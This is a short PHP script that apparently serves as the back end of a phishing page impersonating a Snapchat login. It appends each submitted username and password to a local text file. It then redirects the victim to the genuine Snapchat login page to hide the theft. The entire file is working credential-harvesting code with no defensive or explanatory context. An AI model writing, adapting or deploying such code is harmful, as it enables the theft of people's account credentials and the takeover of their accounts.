<?php

file_put_contents("usernames.txt", "Account: " . $_POST['username'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://accounts.snapchat.com/accounts/login');
exit();
